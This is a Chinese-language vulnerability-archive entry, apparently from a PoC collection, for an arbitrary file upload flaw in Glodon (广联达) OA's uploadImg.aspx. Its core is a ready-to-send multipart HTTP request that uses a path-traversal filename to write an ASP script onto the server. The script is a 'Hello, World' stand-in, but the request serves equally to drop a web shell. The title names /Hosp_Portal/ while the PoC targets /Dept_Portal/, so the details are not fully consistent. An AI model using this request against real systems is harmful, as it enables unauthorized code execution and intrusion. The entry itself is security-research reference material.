---
title: 广联达OA /Hosp_Portal/uploadImg.aspx 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 广联达
product: 广联达OA
published: '2024-04-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/cacbc780-a4a8-49f7-9881-368868b2383b
biupoc_url: https://poc.biu.life/ti/npVeBiXr9ZYx7PCZyD0yGLkekai3LUmJF1Y0J4j2-jrwsNKmsgsnyJSGTWY5NX9B0IeDqW82Y7dVrtos-Ap6FSjpCUzKF8VXX0iSNqCNuTvSFp_mas0s_U_BXQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%E6%8E%A5%E5%8F%A3uploadImg.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6451.html
- https://blog.csdn.net/qq_44905116/article/details/137102773
- https://www.ddpoc.com/DVB-2023-5678.html
- https://github.com/anfugui/11111/blob/main/%E8%81%94%E8%BE%BEOA-UpLoadFile.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BEOA%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
---

# 广联达OA /Hosp_Portal/uploadImg.aspx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/npVeBiXr9ZYx7PCZyD0yGLkekai3LUmJF1Y0J4j2-jrwsNKmsgsnyJSGTWY5NX9B0IeDqW82Y7dVrtos-Ap6FSjpCUzKF8VXX0iSNqCNuTvSFp_mas0s_U_BXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：广联达OA
- **收录日期**：2024-04-16
- **PoC 状态**：Public

## 描述

广联达OA /Hosp_Portal/uploadImg.aspx 存在任意文件上传漏洞。

## PoC

```http
POST /Dept_Portal/uploadImg.aspx HTTP/1.1
Host: 
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 272
Content-Type: multipart/form-data; boundary=00content0boundary00
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36

--00content0boundary00
Content-Disposition: form-data; name="DesignId"

1
--00content0boundary00
Content-Disposition: form-data; name="Filedata"; filename="../../../../b11.asp"
Content-Type: image/png

<% Response.Write("Hello, World") %>
--00content0boundary00--
```

独立文件：[`pocs/2024/2024_广联达oa-hosp-portal-uploadimg-aspx-任意文件上传漏洞.http`](../../pocs/2024/2024_广联达oa-hosp-portal-uploadimg-aspx-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/cacbc780-a4a8-49f7-9881-368868b2383b
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%E6%8E%A5%E5%8F%A3uploadImg.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6451.html
- https://blog.csdn.net/qq_44905116/article/details/137102773
- https://www.ddpoc.com/DVB-2023-5678.html
- https://github.com/anfugui/11111/blob/main/%E8%81%94%E8%BE%BEOA-UpLoadFile.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BEOA%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
